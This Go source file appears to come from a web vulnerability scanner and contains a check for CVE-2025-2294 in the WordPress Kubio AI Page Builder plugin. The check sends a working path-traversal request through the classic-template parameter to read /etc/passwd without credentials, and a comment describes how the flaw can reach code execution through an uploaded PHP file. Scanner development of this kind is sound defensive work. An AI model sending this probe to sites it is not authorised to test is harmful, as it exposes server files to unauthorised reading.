package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WordPressKubio{}) }

const ruleWPKubio = "app.wordpress.cve-2025-2294"

var wpStableTag = regexp.MustCompile(`(?mi)^Stable tag:\s*([0-9][0-9.]*)`)

// WordPressKubio checks WordPress sites for the Kubio AI Page Builder
// plugin's CVE-2025-2294 (before 2.5.2): with
// __kubio-site-edit-iframe-preview set, the page includes the PHP file
// named in __kubio-site-edit-iframe-classic-template, a path not
// confined to the plugin, for anyone: any file read (as PHP), and code
// where a PHP file of the attacker's is on the server (an upload).
//
// On each WordPress install the pages show, where Kubio's readme.txt is
// served (and its stable tag isn't 2.5.2 or later), it asks the home page
// to include ../(...)/etc/passwd: a passwd line in the page is the
// finding. The file holds no PHP, so nothing runs. One GET for the readme,
// one for the probe. Validated on 2.5.1 and 2.5.2 in
// test/labs/wordpress-kubio.
type WordPressKubio struct{}

func (WordPressKubio) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.wordpress-kubio",
		Name: "WordPress Kubio AI Page Builder file inclusion (CVE-2025-2294)",
		Description: "On WordPress with the Kubio plugin, asks the home page to include /etc/passwd through Kubio's " +
			"classic-template parameter: the file in the page means any file is included without credentials.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "wordpress", "php", "lfi"},
		Rules:         []string{ruleWPKubio},
	}
}

func (WordPressKubio) Run(ctx context.Context, env *engine.Env) error {
	fixed, _ := versions.ParseVersion("2.5.2")
	for _, base := range wordpressBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		readme, err := env.HTTP.Get(ctx, base.ResolveReference(&url.URL{Path: "wp-content/plugins/kubio/readme.txt"}).String())
		if err != nil || readme.Response.StatusCode != http.StatusOK || !bytes.Contains(bytes.ToLower(readme.Body), []byte("kubio")) {
			continue
		}
		version := ""
		if m := wpStableTag.FindSubmatch(readme.Body); m != nil {
			version = string(m[1])
			if v, ok := versions.ParseVersion(version); ok && versions.Compare(v, fixed) >= 0 {
				continue
			}
		}
		q := "__kubio-site-edit-iframe-preview=1&__kubio-site-edit-iframe-classic-template=" +
			strings.Repeat("../", 10) + "etc/passwd"
		u := base.ResolveReference(&url.URL{Path: base.Path, RawQuery: q}).String()
		ex, err := env.HTTP.Get(ctx, u)
		if err != nil {
			continue
		}
		m := passwdLine.Find(ex.Body)
		if m == nil {
			continue
		}
		ev := ex.Evidence()
		ev.Highlight = string(m)
		ev.Data = map[string]string{"plugin_version": version,
			"shown": "Kubio's classic-template parameter included /etc/passwd in the page, without credentials"}
		env.Emit(finding.Finding{RuleID: ruleWPKubio, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: "__kubio-site-edit-iframe-classic-template",
				ParameterIn: "query"}, Evidence: ev})
	}
	return nil
}
